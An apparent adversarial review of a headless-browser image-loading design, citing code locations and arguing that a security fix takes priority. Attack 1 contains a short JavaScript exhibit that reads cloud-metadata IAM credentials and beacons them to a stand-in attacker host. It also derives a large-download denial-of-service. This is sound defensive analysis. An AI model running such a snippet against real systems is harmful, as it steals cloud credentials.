# Critique A — image-subresource-loading (v1)

Adversarial pass. Every attack below was re-verified against the code myself (grep + ≤120-line reads) before writing; citations are my own unless attributed. Six attack areas per the critic-A brief: dead-NetworkEngine/SSRF, the ledger `source=="runtime"` bug, srcset arithmetic, complete/error semantics, streaming truncation, rate-limiter interaction.

---

## Attacks

### 1. The SSRF finding is factually right but dispositionally wrong: the artifact keeps the image lane as the deliverable and files a live full-read cloud-metadata SSRF as a "precondition" — a priority inversion the workflow's own rules resolve against this topic's framing

**Claim under attack.** 02-research.md Discovery #1: "Python `NetworkEngine` is dead code (NEW BUG, security + parity class) … the image lane should treat **gating `do_request`/`host_fetch` as a precondition**" and the verdict table still scores H1 "**PROVEN** (with one precondition + two corrections)" with the image lane as the deliverable.

**Attack.** The facts are correct — I verified them independently and they are *worse than filed* (see below) — but the disposition inverts the priority. The 00-brief's own success criterion (item 4) reads: "**prove no bypass: enumerate the fetch entry points and show all route through the same gate**." My enumeration proves the opposite for the Python lane: the entry points do not route through any gate. Under the brief's own criterion, this topic cannot be declared successful as scoped; an accepted image lane would gate `host_fetch_image` while the page's own `fetch()` — a strictly stronger read primitive — remains ungated. Security theater: the attacker never needs `<img>`.

**Evidence — the full ungated Python surface (all verified today):**

| Entry point | Path (file:line) | Gates today | Primitive | Severity |
|---|---|---|---|---|
| JS `fetch()` | minidom.js:11124 → runtime.py:759 `host_fetch` → :903 `do_request` → :713-731 `curl_sync.request` | operator net rules + SW only (runtime.py:787-901); **no SSRF/robots/trackers/rate** | **full read**: body[:800_000] returned to JS (runtime.py:989-994) | **CRITICAL** |
| XHR | minidom.js:11434-11435 → same `host_fetch` | same | full read | **CRITICAL** |
| `sendBeacon` | minidom.js:11675-11676 → `host_fetch` POST | same | blind write, arbitrary body | **CRITICAL** |
| EventSource | minidom.js:11178 → `host_fetch` GET | same | full read of SSE body | HIGH |
| Injected `<script src>` | runtime.py:216-222 `curl_sync.get` — **bypasses even the operator net rules** | none | response executed as code | HIGH |
| Modules / dynamic import | runtime.py:658-659 `curl_sync.get` | none | response executed as code | HIGH |
| iframes | frames.py:819 raw `fetch()` (framing check only *post-download*, frames.py:826+) | none | full read into page tree / agent view | HIGH |
| Stylesheets | styles.py:41-96 `client.get` | mixed-content/tracker/CSP only; **no SSRF, no robots** | blind fetch; CSS into ledger/cascade | MEDIUM |
| Page navigation | session.py:722 `goto` → read.py:200 `read_live` → :215 raw `fetch()`, `follow_redirects=True` (fetch.py:100) | none | full read (operator-initiated; redirect chains attacker-influenced) | MEDIUM |
| Forms (GET/POST/login/upload) | session.py:980/982, :1583, :2220 raw `fetch()` — **page-supplied action URLs** | none | full read/write | MEDIUM |

**The end-to-end exhibit (Python lane, TODAY, no img lane needed):**
```js
// any page the agent visits, e.g. https://attacker.example
const role  = await (await fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')).text();
const creds = await (await fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/' + role.trim())).text();
navigator.sendBeacon('https://attacker.example/loot', creds);   // exfil through the same ungated lane
```
- Step 1-2 reach `curl_sync.request` with **no `ip_filter.check_url` anywhere on the path**. Repo-wide grep: `ip_filter` is imported by exactly ONE file — `network.py:27` — the dead engine. The SSRF guard (ip_filter.py:31 blocks `169.254.0.0/16`; :50 blocks `metadata.google.internal`) was built for exactly this and has zero live call sites.
- The 800 KB returned to JS (runtime.py:989-994) is ample for IAM credentials; step 3 exfiltrates through the equally-ungated beacon lane.
- The Rust lane blocks steps 1-2 at network.rs:322-325 (`ip_filter.check_url`, `block_private_ips: true` default :57) — the asymmetry is real, and the guard's existence proves the intent the Python lane silently lost.

**Adjudication of the priority inversion.** The GATING FIX is the headline deliverable; the image lane is second. Reasons: (a) severity — live full-read cloud-metadata SSRF (the canonical cloud-compromise primitive) vs. a conformance gap (no images); (b) blast radius — every Python network path, not just images; (c) cost — the research itself prices the fix as "one inline gate helper at the top of `host_fetch`" (02-research.md H1 precondition answer), strictly smaller than the ~520-LOC image lane; (d) workflow fit — WORKFLOW.md §2 says "The parent promotes discoveries to new topics"; Discovery #1 is promoted-topic material, not a footnote. Process risk if not inverted: the parent scores this topic, ships images, and the SSRF has no owner. H1's verdict "PROVEN (with one precondition)" is not honest scoring language for a hypothesis whose own disprove-test ("any img fetch observed that did not pass gates", 01-proposal.md H1) is satisfiable while the page exfiltrates through `fetch()`.

**Severity: BLOCKER** — not for factual accuracy (the finding is real and verified) but for disposition: v1 cannot be accepted with the image lane as the deliverable and the gating fix as an unowned "precondition."

---

### 2. H5's "corrected predicate" fails its own pinned test case (c) — the fix for the field-confusion bug contains a new field-confusion-class bug

**Claim under attack.** 02-research.md H5 "Corrected predicate":
> `AND NOT ( r.initiator_type == "img" ... AND NOT "/api/" in r.url AND NOT url ends (".json",".graphql") )` … "equivalently: img-initiator immunizes ONLY against the fetch/xhr-initiator arm, never against json content-type or /api/ paths"

and its own test case (c): `…/v1/users` + `application/json` + initiator img ⇒ **API**.

**Attack.** The formal predicate contradicts both its own equivalence comment and its own test (c). Derivation: for case (c) — url `…/v1/users` (no `/api/`, no `.json` suffix), ct `application/json`, initiator `img`:
- Clause 1 `NOT is_image`: ct not `image/*`, path not an image ext ⇒ true.
- Clause 2 (`"/api/" OR json-ct OR initiator∈{fetch,xhr} OR .json/.graphql`): json-ct ⇒ true.
- Clause 3 `NOT (img AND no-/api/ AND no-.json-end)`: inner = (T ∧ T ∧ T) = T ⇒ clause 3 = **false**.
- `is_api = T ∧ T ∧ F = false` — but the research asserts this record **is** an API ("json ct beats initiator").

The third clause is also provably redundant for its stated purpose: `initiator_type` is single-valued, so a record with `initiator_type == "img"` can never satisfy the `initiator_type in ("fetch","xmlhttprequest")` arm — the arm the carve-out claims to neutralize. The clause's only possible effect is to wrongly de-classify json-content-type records (exactly case (c)). The fix is to delete clause 3 entirely; the comment was right, the predicate was not. The research fixed the proposal's internal inconsistency (H5 verdict line: "the formal predicate contradicts its own test case (c)") and then shipped a correction that still fails the same test — the `.css`-bug class recurring inside the correction of the `.css`-bug class.

**Severity: BLOCKER** (as written, H5's central artifact is internally inconsistent; the fix is a one-line deletion, but the artifact cannot be accepted as-is).

---

### 3. The Rust-side misclassification is universal, not conditional: every Rust transport record is an "API" today via `Default` initiator_type — the research materially understated its own finding

**Claim under attack.** 02-research.md H5: "Rust `is_api_record` … has NO static exclusion at all (a `.css` fetched via page `fetch()` or an `/api/`-pathed image WOULD pass)" — phrased as a conditional.

**Attack.** It is not conditional; it is universal. `NetworkRecord::default()` sets `initiator_type: "fetch"` (telemetry.rs:230), and every transport record appended by the Rust NetworkEngine is built with `..Default::default()` and **never sets `initiator_type`** (network.rs:663-682, the `source: "network"` completion record; same at :225-237 rule-block). `is_api_record` (telemetry.rs:277-288) matches `r.initiator_type == "fetch"` unconditionally. Therefore **every Rust page navigation, every stylesheet/script/iframe subresource fetched through `net.fetch`, is classified as an API in `net.apis` today** — not merely "a fetch()-initiated .css would pass." The record_runtime_batch path (telemetry.rs:484-488) independently defaults `initiatorType` to `"fetch"` when the batch item omits it, so the same holds for JS-observed records lacking an explicit initiator. The tests pass anyway because they construct records with explicit initiator values (telemetry.rs:1715-1727) — production and test paths diverge, which is precisely how this class of bug survives a green suite.

Consequence for H5: the Rust-side fix is not "add an exclusion + image arm" — `initiator_type` must first be *populated truthfully* per record (navigation vs subresource vs img), or the exclusion list fights a default that mislabels 100% of transport traffic.

**Severity: MAJOR** (strengthens H5's necessity, but the written fix would under-repair the Rust lane).

---

### 4. H3 was never validated against the repo's own real page: `testhtml/test1.html` uses media forms the design's evaluator does not name, per-`<source>` `sizes` is unspecified, and the type-capability matrix would reject every webp source on today's crate features

**Claim under attack.** 01-proposal.md H3: "a tiny media-condition evaluator for `(max-width: Npx)`/`(min-width: Npx)`/`(width…)`"; "`<picture>`: first `<source>` whose `media` matches … AND whose `type` is in the **decode-capability matrix** (H2 ladder: `image/jpeg`, `image/png`, `image/webp` **once the crate feature lands**…)"; "2. Compute source size S from `sizes`". 02-research.md H3 verified the spec arithmetic and the persona examples but never ran the design against real markup.

**Attack.** The repo contains a real 9,263-line page (`testhtml/test1.html`, bcassetcdn.com) exercising `<picture>` — cited by **neither** 01-proposal.md nor 02-research.md. My extraction of that fixture:

- 20 `<picture>`, 15 `<source>`, 23 `<img>`.
- Media attributes: `(width > 640px)` ×5 and `(width <= 640px)` ×5 — **CSS Media Queries Level 4 range syntax exclusively; zero `max-width`/`min-width` forms** (test1.html:5495-5500). The proposal's evaluator names the two legacy forms; "(width…)" is an ellipsis doing load-bearing work. If range syntax is unimplemented, `matchMedia` returns `false` (minidom.js:5354-5356) and per the design's own rule no source matches ⇒ fall-through to the third `<source>` (no media, unconditional) ⇒ the page loads **PNG fallbacks instead of webp** on every hero — wrong format, wrong resolution, ~2-3× bytes. The design must specify MQ4 range parsing (`(width > Npx)`, `(width <= Npx)`) or it diverges from Chrome on the repo's own fixture.
- The unconditional third `<source>` has **no `media` and no `type`** (test1.html:5499-5500). The design's rule "first source whose `media` matches AND whose `type` is in the decode-capability matrix" is undefined for both absences. Worse: if type-absent sources are filtered by the capability matrix via URL extension, then on today's crate features (Cargo.toml:54: `features = ["jpeg", "png"]` — **no webp**) the webp sources are rejected and the PNG source wins — the exact wrong-format outcome, now *caused by the design* rather than by a parsing gap. Per spec (and real Chrome), a `<source>` without `type` skips the type check entirely; the design must say so.
- **Per-source `sizes` is unspecified.** The design computes S from "`sizes`" (proposal step 2) with no statement of *whose* sizes; the `<picture>` integration (proposal H3 mechanism) never says the winning `<source>`'s own `srcset`/`sizes` are re-selected with its sizes. Per spec (§4.8.4.3.8, which the research itself quotes for src-as-candidate), selection runs per source element with that source's sizes. Constructed divergence: `<source media="(max-width: 600px)" srcset="s-400.jpg 400w, s-800.jpg 800w, s-1600.jpg 1600w" sizes="800px">` + `<img srcset="…" sizes="400px">`, persona DPR 2, W 480 ⇒ correct (source's S=800): threshold w ≥ 2·800=1600 ⇒ `s-1600.jpg`; as-written (img's S=400): threshold 800 ⇒ `s-800.jpg` — half the necessary resolution silently downloaded.
- `loading="false"` on 4 real images (invalid per spec ⇒ Eager; the design's `loading != "lazy"` test happens to handle it — luck, not design), `loading="lazy"` on 16/23 — the lazy queue is the dominant path on this page class.

Separately, on my task's own hypothesis — "sizes unparsed would be a BLOCKER gap": **not confirmed.** The proposal does parse `sizes` (step 2) and 02-research.md spec-verified the parse (§4.8.4.3.11); moreover test1.html uses **no `sizes` attributes at all** (all its srcsets are descriptor-less candidate lists ⇒ density 1 each ⇒ dedup-keep-first). The real gaps are the three above, not a missing sizes parser.

**Severity: MAJOR** (wrong candidate = wrong bytes downloaded, the exact failure H3 exists to prevent, demonstrated on the repo's own fixture).

---

### 5. The complete/error state machine is pinned for only 2 of 4 states, and two brief-required surface items (`decoding` attribute, `decode()` method) are designed nowhere

**Claim under attack.** 02-research.md counterexample #7: "Budget-skip vs no-source: skip ⇒ error + complete=true + dims 0 + currentSrc retained …; `<img>` with no src/srcset ⇒ no error, complete=true immediately … Two different true-states — the lane must distinguish or it will fire spurious error events on attribute-less images."

**Attack.** The research identifies the state-machine hazard, pins two states, and stops. The spec's `complete` getter (quoted by the research itself) has four conditions — leaving two design states undefined:
- **Pending/unavailable** (the dominant state): a `loading="lazy"` image below the fold has a selected source but no fetch yet ⇒ per the quoted getter (condition (c) fails: request not "completely available") `complete` must read **false**, and no `error` may fire. Neither 01 nor 02 states this. On test1.html's class (16/23 lazy), an implementer who mirrors only the two pinned states will read `complete=true` (like no-source) or fire spurious errors — either breaks lazy libraries that poll `complete`.
- **NaturalWidth-before-load**: getter returns 0 while unavailable — unstated, though it follows from the research's own quote; should be pinned because `naturalWidth == 0` is *also* the broken-state value, and libraries distinguish "not loaded yet" from "broken" by re-polling `complete`.

**`decoding` attribute: designed nowhere.** The brief (00-brief.md §2) requires "`decoding` attr semantics (async decode → `requestAnimationFrame` checkpoint)". Grep of 01-proposal.md: zero design occurrences (the only "decoding" hits are prose about naive full-decode cost, 01-proposal.md:9); 02-research.md only greps the token in minidom (0 hits, :173). A brief-listed deliverable silently dropped between S1 and S2.

**`decode()` method: verified but not designed.** 02-research.md verification trail §13 pins the spec's `decode()` (promise; EncodingError on broken) — but the DOM surface in H1/H4 (01-proposal.md) never includes it, and minidom has no `img.decode` (grep: only TextDecoder-style `this.decode = function (buf)` at minidom.js:8279). Modern lazy loaders and `next/image`-class code call `await img.decode()`; under the design they get a TypeError, not an EncodingError — an unhandled divergence on the exact pages this topic targets.

**Load-after-error: spec-conformant, with one honest note.** The design fires no `load` after `error` absent a new selection (no DPR re-entry is disclosed) — spec-correct; the retry lane exists only via attribute mutation (re-enqueue), which is also real-browser behavior. 0×0 after error is the ad-blocker state real libraries already tolerate — the degradation path holds. No attack here; recorded under What survives.

**Severity: MAJOR** (underspecified states + two missing brief-required surfaces; all fixable in revision, but the state table as delivered is incomplete).

---

### 6. Streaming truncation: the research's M3 honesty note covers only the Python img callable and misses that **no lane in either codebase truncates at the transport layer today** — including the Rust `net.fetch` path H1 routes images through

**Claim under attack.** 02-research.md M3: "the design must therefore truncate at the transport layer (streaming read with early break), not post-download, or the bound bounds memory, not network. Python nuance: `do_request` reads the whole `curl_sync`/httpx response today — the img callable must stream-and-stop at b_img."

**Attack.** Verified and **systemic** — the research names the Python img callable; the condition holds for every existing transport path in both lanes:
- Python `do_request` (runtime.py:713-731): `curl_sync.request`/`sync.request` return the **whole body** (`resp.content or b""`) — and `do_request` applies **no byte cap at all** (the ledger's `sealed` 256 KiB slice at runtime.py:958-960 and the 800 KB JS return at :989-994 are post-download memory cuts). The SW cache declines >2 MB bodies (cache.py:12 `MAX_BODY_BYTES = 2*1024*1024`, :133) — only *after* the full download.
- Python `fetch.py` (navigation lane): `_fetch_impersonated` reads `raw = response.content` then truncates (`fetch.py:304-307`); `response_to_result` likewise (:191-194). The 8 MB `DEFAULT_MAX_BYTES` (fetch.py:19) is a **memory cap, not a transport cap**.
- Rust `fetch::fetch`: `let raw = response.bytes().await` — full body into memory, then slice (fetch.rs:133-137).
- Rust `net.fetch` (the exact path H1 routes images through): the body loop **does** stream chunks (network.rs:595-605) but **never breaks early at the cap** — it extends until EOF, then truncates at :609-611. The early-break is a one-line fix that exists nowhere; the img lane via `net.fetch` inherits full-body accumulation.

**The DoS derivation (2 GB image URL):**
- *Python curl_sync path:* bounded only by `timeout=12` (runtime.py:688) — curl's timeout spans the whole transfer ⇒ cap ≈ bandwidth×12 s ≈ **1.5 GB downloaded into RAM at 1 Gbps** for one call; the full `resp.content` plus `resp.text` decode (binary via replacement chars can inflate ~1 byte→3 bytes) ⇒ peak RSS several GB per hostile fetch. A JS loop re-issues it serially (host_fetch is synchronous, minidom.js:11133).
- *Python httpx fallback path:* `timeout=12` is httpx **per-read-op** (read timeout per chunk, not total) — a drip-feed server holds the transfer **unboundedly**; memory grows without any wall-clock bound.
- *Rust path:* the reqwest client is built with **no timeout** (network.rs:160-162 `Client::builder().cookie_provider(...).build()`) and the chunk loop has no early break ⇒ unbounded time and unbounded `raw_bytes` accumulation, truncated to 10 MB only after EOF.
- Under the H1+H4 design *without* streaming, `<img src="https://host/2GB.jpg">` downloads 2 GB (Rust lane: unbounded; Python: ≥1.5 GB) and *then* truncates to b_img — the "exact 10 MB bound" (M3) bounds memory-after-truncation, not the network, in every lane.

**Severity: MAJOR** (the honesty claim in H4/M3 is correct only as a forward requirement; the current-state exposure and the Rust-side gap are unquantified in 02, and the early-break fix must land in `net.fetch`'s chunk loop too, not only in the new Python callable).

---

### 7. Rate-limiter adversarial case: the queue has **no count bound**, so wall-clock is unbounded (derived: ~6.7 min for an 8 MB budget of 1 KB pixels), the Python img lane has **no pacing at all** (unflagged cross-lane divergence), and 02's proposed mitigation cites a design property the proposal never states

**Claim under attack.** 02-research.md counterexample #8: "60 single-host eager images ⇒ ≈ 2.75 s serialized … Either disclose or make the img dispatch pattern spread over rAF checkpoints (**which the queue design already has**)."

**Attack.** Three parts:
- **The 2.75 s figure re-derives exactly** — GCRA burst 5, interval 50 ms (network.rs:58-59), `acquire` sleeps to the token (rate_limiter.rs:107-125): (60−5)×50 ms = 2.75 s. No attack on the arithmetic.
- **The 1000-image adversarial page:** the per-page budget B bounds **bytes, not count**. 1000 × 1 KB pixels = 1 MB < 8 MB ⇒ no budget skip ⇒ all dispatch ⇒ (1000−5)×50 ms ≈ **49.75 s** of serialized sleep. Worse, the honest bound is count-driven: n_max ≈ B/s_min; with ~1 KB pixels n ≈ 8,000 ⇒ (8000−5)×50 ms ≈ **6.7 minutes** of wall-clock inside the eager queue — and the Rust host dispatch is `block_in_place` (runtime.rs:522-528), synchronous from JS per call. A hostile pixel-storm page (or an honest gallery with 1000 thumbnails) stalls the engine turn for minutes. The proposal's H1 math checks `used + 0 < B` before each dispatch and bounds nothing else; there is no queue-count cap analogous to `max_sheets: 12` (styles.py:46). Secondary: 1000 img records at ~1 entry each crowd the Python ledger's `max_records=1000` (telemetry.py:500), evicting the page's other evidence — itself worth a disclosure line.
- **"the queue design already has [spreading]" is false.** 01-proposal.md H1 says the eager queue is "dispatched at a checkpoint (after parse / next `requestAnimationFrame`)" — dispatched **at** a checkpoint, with no per-checkpoint batch bound stated anywhere in 01 or 02. The research's mitigation rests on a property the design does not contain.
- **The Python side has the opposite hole:** H1's Python design composes mixed-content/CSP/tracker/SSRF/robots inline then `do_request` — **no rate limiting** (the NetworkEngine's rate gate at network.py:177-179 is dead code; `do_request` has none). So the same page fires 60 images unpaced in the Python lane (hammering the host — 429/ban risk, a behavior-parity tell) and paced over 2.75 s in Rust. Cross-lane behavioral divergence on identical markup, unflagged in 02.

**Required disposition (derived):** a per-page image-count cap (or per-checkpoint dispatch bound, e.g. Chrome's 6-per-host heuristic mapped to rAF batches), a queue-length bound with an honest `skipped:image-count` disposition, and a stated pacing policy for the Python lane. Disclose all three or the adversarial page produces minute-scale stalls / bans.

**Severity: MAJOR.**

---

## What survives

Explicitly — what I attacked and could not break:

1. **Both srcset persona worked examples.** Re-derived from scratch: Persona A — W=1280 > 600 ⇒ S=800; d={0.5, 1.0, 1.5, 2.0, 3.0}; first ≥ DPR 2 ⇒ 2.0 ⇒ `hero-1600.jpg`. Persona B — 480 ≤ 600 ⇒ S=100vw=480; d≈{0.833, 1.667, 2.5, 3.333, 5.0}; first ≥ 3 ⇒ 3.333 ⇒ `hero-1600.jpg`. The non-obvious "both personas pick the same file" outcome is genuinely correct (higher DPR offsets smaller slot).
2. **The all-below-DPR clamp.** DPR 3 vs `srcset="a.jpg 400w, b.jpg 800w", sizes="800px"` (d={0.5, 1.0}) ⇒ no d ≥ 3 ⇒ **last** candidate b.jpg (largest), per the quoted "otherwise the last image source in candidates." The proposal/research rule handles it; and src is correctly *not* a candidate when w-descriptors exist (§4.8.4.3.8) — the research's counterexample #3 holds.
3. **The dedup-keep-first + ascending-sort tie-break** and the density example {1x, 1.5x, 2x, 3x} @ DPR 2 ⇒ `c.jpg` (≥ counts) — consistent with the quoted spec text; `srcset="a.jpg 800w, b.jpg 800w"` ⇒ a.jpg.
4. **The research's DISPROVEN of the proposal's mixed-w/x rule.** The proposal's "mixed forms ⇒ invalid srcset ⇒ fall back to src" (01-proposal.md H3 step 1) is wrong; the research's correction (per-candidate parse errors only; nothing invalidates the whole srcset; densities normalize across mixed forms) is right, and my re-derivation of `srcset="a.jpg 400w, b.jpg 2x"` (d={0.5, 2.0}; DPR 1 ⇒ a.jpg; DPR 2 ⇒ b.jpg; no src fallback) confirms it.
5. **The dead-NetworkEngine facts.** Independently verified: exactly 2 import/assign sites (session.py:49, :276), zero call sites; `shell.py:468`'s `self.network` is `NetworkLedger`, a different object; page nav is raw fetch (read.py:215).
6. **The budget-skip semantics.** Spec-verified against the quoted `complete`/`naturalWidth` getter text: broken + queued error + `complete=true` + dims 0 + `currentSrc` retained; no `load` after `error` absent re-selection (attribute mutation re-enqueues — the retry lane exists and is real-browser-shaped); the no-source state fires no error. The ad-blocker precedent mapping (ERR_BLOCKED_BY_CLIENT ≈ 404 ≈ error) holds.
7. **The `source=="runtime"` bug facts.** Verified at both sites (telemetry.py:734, sdk.py:69); Python ledger source values are exactly {"httpx" (telemetry.py:554), "runtime" (:628)} — "fetch"/"xhr" are dead literals and the arm reduces to `source=="runtime"`; every extensionless runtime record is an API today. The countable exhibit: on the repo's own `testhtml/test1.html` there are **47 `.webp` URLs** — `.webp` absent from both 12-extension lists ⇒ post-img-lane, that one page would inject ~47 image URLs into `net.apis` (against ~0-10 real API endpoints — image traffic outnumbering real APIs in the "API" catalog). Plus the extensionless classes already live today: GA4 `/g/collect` beacons, GTM `/gtag/js` (ends `/js`, not `.js` — escapes the endswith check), `esm.sh/*` module imports.
8. **The 2.75 s GCRA arithmetic** (see attack 7 — the number is right; the disposition is not).
9. **H2 byte layouts** (spot-check of the four worked examples: SOF `03 84`/`06 40` ⇒ 900/1600; IHDR `00 00 02 80`/`00 00 01 E0` ⇒ 640/480; VP8X `3F 06 00`+1 ⇒ 1600; ispe `00 00 06 40`/`00 00 03 84` ⇒ 1600/900) — internally consistent and matching the reference parsers the research cited; the M1 cost ratios re-derive (1.44e6 px / 30 B ≈ 4.8e4; 5.76 MB/30 B ≈ 1.9e5).
10. **The M3 10 MB bound arithmetic** — correct *given* transport-layer truncation; my attack (6) is that no current lane implements the premise, not that the bound is misderived.

## Scoring inputs

| Dimension | Score | Justification |
|---|---|---|
| Evidence | 7 | ~30 file:line citations independently re-verified with zero fabrications found; two real new bugs; but the Rust misclassification is materially understated (universal, not conditional), the corrected predicate self-contradicts, and H3 was never run against the repo's own real fixture sitting in `testhtml/`. |
| Feasibility | 7 | Inline-gate pattern and host-callable precedent genuinely exist (styles.py:41-96, runtime.py:1009); but the gating precondition must land first, transport-layer streaming exists in NO lane today (new work in both, including a `net.fetch` chunk-loop early-break), and the predicate needs another revision. |
| Impact | 8 | Gating fix is Tier-0 security (full-read metadata SSRF today); img lane unlocks lazy-gated content, beacons, vision tier; net.apis repair unblocks Site-as-SDK — but impact is misallocated while the security fix is a precondition footnote. |
| Novelty/Honesty | 7 | Strong honesty moves (downgrading its own TLS-parity justification, disproving the proposal's mixed-w/x rule, two new bugs); but "PROVEN with precondition" for H1 and "queue design already has" (attack 7) are overstatements — the honesty lapses are in disposition claims, not evidence. |
| Risk-fit | 7 | Robots-off default, cap divergence, and Rust pacing found — but Python no-pacing divergence, the universal Rust API classification, the MQ4-range-syntax gap, and the unowned-SSRF process risk are unaddressed. |

Average 7.2 → **REVISE** territory (my input; parent reconciles with critics B/C). Blocking items for v2: promote the gating fix to headline (attack 1), fix the predicate to match its own test (attack 2), populate Rust `initiator_type` truthfully (attack 3), pin the MQ4/per-source-sizes/type-absent rules against `testhtml/test1.html` (attack 4), complete the 4-state table + `decoding`/`decode()` (attack 5), require transport-layer early-break in both lanes (attack 6), and bound the queue count + state the Python pacing policy (attack 7).

## Verification trail

All checks this pass (grep + ≤120-line windows; no file read linearly):
1. **Dead NetworkEngine** — `grep -rn "NetworkEngine" webresearch/*.py` → exactly session.py:49 (import), :276 (assignment), network.py:40 (class), :300 (singleton). `grep "self\.network\."` → shell.py NetworkLedger methods only; **zero** `.fetch(` on `session.network`. Navigation: session.py:722-737 (`goto` → `read_live`), read.py:200-215 (`read_live` → raw `fetch(url, client=client)` at :215). Forms: session.py:980/982, :1583, :2220 raw `fetch(`. Frames: engine/frames.py:819 raw `fetch(` (framing check post-fetch :826+). Styles: engine/styles.py:41-96 read (gates: disabled/media/mixed/tracker/CSP/client.get/status/cross-origin/1MB/SRI; no SSRF/robots; `resp.text` read before the 1 MB check — another post-download cap).
2. **SSRF guard orphaned** — `grep -rn "ip_filter|check_url" webresearch/` → only network.py:27 (import) and :108 (call, inside dead engine). ip_filter.py:1-14 (blocked list incl. `169.254.0.0/16` :31, `metadata.google.internal` :50), :55-66 (`WR_ALLOW_PRIVATE_IPS` default logic), :168-172 (`check_url`). Rust contrast: network.rs:57 (`block_private_ips: true`), :322-325 (SSRF gate), session.rs:640-645 (goto → network.fetch), frames.rs:275-283 (iframes → network.fetch, is_subresource).
3. **Python host_fetch path** — runtime.py:686-731 (sync clients; curl_sync timeout=12 at :688; `do_request` :713-731 full-body returns, no cap), :759-905 (host_fetch: net rules :787-870, SW :855-901, do_request call :903), :905-1009 (ledger record :942-963, `initiatorType: "fetch"` :950, sealed 262144 :958-960, body[:800_000] JS return :989-994, CORS :966-981, add_callable :1009). Injected scripts: runtime.py:190-225 (`curl_sync.get` :216-222, bypasses net rules). Modules: :650-665. minidom.js entry points: fetch :11124, XHR :11434-11435, sendBeacon :11675-11676, EventSource :11163-11200 (host_fetch at :11178), SW :11764-11767.
4. **fetch.py caps** — :19 (`DEFAULT_MAX_BYTES = 8_000_000`), :100 (`follow_redirects=True`), :186-194 (`response_to_result`: full `response.content` at :191 then slice :192-194), :298-307 (`_fetch_impersonated`: `raw = response.content` at :304 then truncate :305-307; `_note_response`; session cookies), :18 (DEFAULT_TIMEOUT=20.0), :20 (DEFAULT_IMPERSONATE). SW cache: cache.py:11-12 (`MAX_ENTRIES=200`, `MAX_BODY_BYTES = 2 MB`), :133 (skip >2MB — post-download).
5. **Rust transport caps** — fetch.rs:94-140 (`fetch`: `response.bytes().await` full read :133, truncate :134-137; `max_bytes` param). network.rs:595-611 (chunk loop `raw_bytes.extend_from_slice` with **no early break**; truncate after EOF :609-611), :155-171 (reqwest `Client::builder()` — **no timeout**), :55-66 (config defaults: rate 50 ms/5, robots **false** :61, max_bytes **10 MB** :65).
6. **Rate limiter** — rate_limiter.rs:19-30 (GCRA params; tau = interval×(burst−1)), :60-79 (`reserve`), :107-125 (`acquire` sleeps; re-check after sleep).
7. **Ledger predicates** — telemetry.py:541-585 (`_append`; `_on_request` source=**"httpx"** :554), :608-686 (`record_runtime`: source=**"runtime"** :628; `initiator_type` from initiatorType :638), :717-760 (`discover_apis`: static-ext skip :727 — 12 exts, no `.webp`/`.avif`; `source in ("runtime","fetch","xhr")` :734), :500 (`max_records=1000`). sdk.py:17-21 (`_STATIC_EXTS`), :60-79 (`_is_api_record`; source arm :69). Rust: telemetry.rs:194-245 (NetworkRecord; **Default initiator_type="fetch"** :230; comment :270-275), :277-288 (`is_api_record` — no exclusion arm), :426-495 (`record_runtime_batch`; initiatorType **unwrap_or("fetch")** :484-488), :902-927 (`discover_apis` iterates all records), network.rs:225-237 + :663-682 (transport records via `..Default::default()` — initiator_type never set). Tests: telemetry.rs:1337-1361, :1699-1731 (explicit initiator values in test records — diverge from production path).
8. **testhtml/test1.html** (real page, 9,263 lines) — 20 `<picture>`, 15 `<source>`, 23 `<img>`; media forms: `(width > 640px)` ×5, `(width <= 640px)` ×5 (MQ4 range syntax only; sample block :5491-5503); `loading="lazy"` ×16, `loading="false"` ×4; **0 `sizes` attributes**; image URL extensions: 47 `.webp`, 35 `.png`, 30 `.svg`, 2 `.jpg`.
9. **minidom facts** — devicePixelRatio=2 :11937; innerWidth=1280 :13152; matchMedia→false :5354-5356; setAttribute :1035; rAF :4470; IO :5031-5068; `img.decode` absent (only TextDecoder at :8279); host_fetch sync note :11132-11133.
10. **Cargo** — dosh-browser-core/Cargo.toml:54 (`image = "0.25.10"`, features exactly `["jpeg","png"]` — no webp today).
11. **Topic artifacts** — 00-brief.md, 01-proposal.md, 02-research.md read fully; `decoding` grep in 01/02 → prose-only hits (01:9; 02:173 grep log); research's `complete`-getter quotes at 02-research.md:72-74 (used as the normative anchor for attack 5, per its own extraction from html.spec.whatwg.org fetched in S2 — not re-fetched this pass; my attack checks the design against the quoted text, which is internally consistent with the WHATWG img section).
12. **Not re-verified this pass (accepted from 02 with spot-checks):** crate-source layout citations (zune-jpeg/png/image-webp/libheif — registry paths), the live spec fetches (§13 of 02's trail), and HTTP-Archive distribution assumptions A1/A2 (02 declares them unverifiable from this repo — I concur with that declaration and did not re-derive it).
